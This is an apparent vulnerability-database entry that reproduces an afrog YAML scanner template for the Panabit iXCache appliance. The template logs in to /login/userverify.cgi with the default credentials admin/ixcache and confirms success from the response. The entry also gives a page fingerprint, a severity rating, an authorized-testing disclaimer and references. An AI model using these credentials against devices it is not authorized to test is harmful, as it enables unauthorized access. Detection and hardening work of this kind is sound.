---
title: 'panabit-ixcache-default-password: Panabit Ixcache Default Password'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Panabit Ixcache
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/panabit-ixcache-default-password.yaml
biupoc_url: https://poc.biu.life/ti/KddJ62uDbss-Quaj_EABoQjFJgEUuSIkAYgPpiVuSlEezfZW_hn6GFc4c7zXR7NywcNRuPuF_ASQWTDZdVVPqMu7kFck5wrisQ
references:
- https://s4e.io/tools/panabit-ixcache-default-login-scanner
- https://zhuanlan.zhihu.com/p/646610392
- https://github.com/emadshanab/Goby_POC10/blob/main/README.md
- https://mygit.osfipin.com/release/51966753
- https://bbs.panabit.com/thread-11771-1-1.html
- https://github.com/qingchenhh/dicer/blob/main/%E5%B8%B8%E8%A7%81%E7%9A%84%E7%B3%BB%E7%BB%9F(%E8%AE%BE%E5%A4%87)%E9%BB%98%E8%AE%A4%E5%8F%A3%E4%BB%A4%E6%94%B6%E9%9B%86.md
- https://www.pizz.top/archives/panabit-chang-yong-ming-ling-shou-ce
- https://topic.alibabacloud.com/a/panabit-monitoring-installation-tutorial_8_8_20054193.html
- https://github.com/emadshanab/goby-poc
- https://www.ddosi.org/afrog/
---

# panabit-ixcache-default-password: Panabit Ixcache Default Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/KddJ62uDbss-Quaj_EABoQjFJgEUuSIkAYgPpiVuSlEezfZW_hn6GFc4c7zXR7NywcNRuPuF_ASQWTDZdVVPqMu7kFck5wrisQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Panabit Ixcache
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

body="<title>iXCache</title>"

## PoC

```yaml
id: panabit-ixcache-default-password

info:
  name: Panabit Ixcache Default Password
  author: B1anda0
  severity: high
  verified: true
  description: |-
    body="<title>iXCache</title>"
  tags: panabit,ixcache,defaultpassword
  created: 2023/10/30

rules:
  r0:
    request:
      method: POST
      path: /login/userverify.cgi
      body: username=admin&password=ixcache
    expression: response.status == 200 && response.body.ibcontains(b"URL=/cgi-bin/monitor.cgi")
expression: r0()
```

独立文件：[`pocs/2025/2025_panabit-ixcache-default-password-panabit-ixcache-default-password.yaml`](../../pocs/2025/2025_panabit-ixcache-default-password-panabit-ixcache-default-password.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/panabit-ixcache-default-password.yaml
- https://s4e.io/tools/panabit-ixcache-default-login-scanner
- https://zhuanlan.zhihu.com/p/646610392
- https://github.com/emadshanab/Goby_POC10/blob/main/README.md
- https://mygit.osfipin.com/release/51966753
- https://bbs.panabit.com/thread-11771-1-1.html
- https://github.com/qingchenhh/dicer/blob/main/%E5%B8%B8%E8%A7%81%E7%9A%84%E7%B3%BB%E7%BB%9F(%E8%AE%BE%E5%A4%87)%E9%BB%98%E8%AE%A4%E5%8F%A3%E4%BB%A4%E6%94%B6%E9%9B%86.md
- https://www.pizz.top/archives/panabit-chang-yong-ming-ling-shou-ce
- https://topic.alibabacloud.com/a/panabit-monitoring-installation-tutorial_8_8_20054193.html
- https://github.com/emadshanab/goby-poc
- https://www.ddosi.org/afrog/
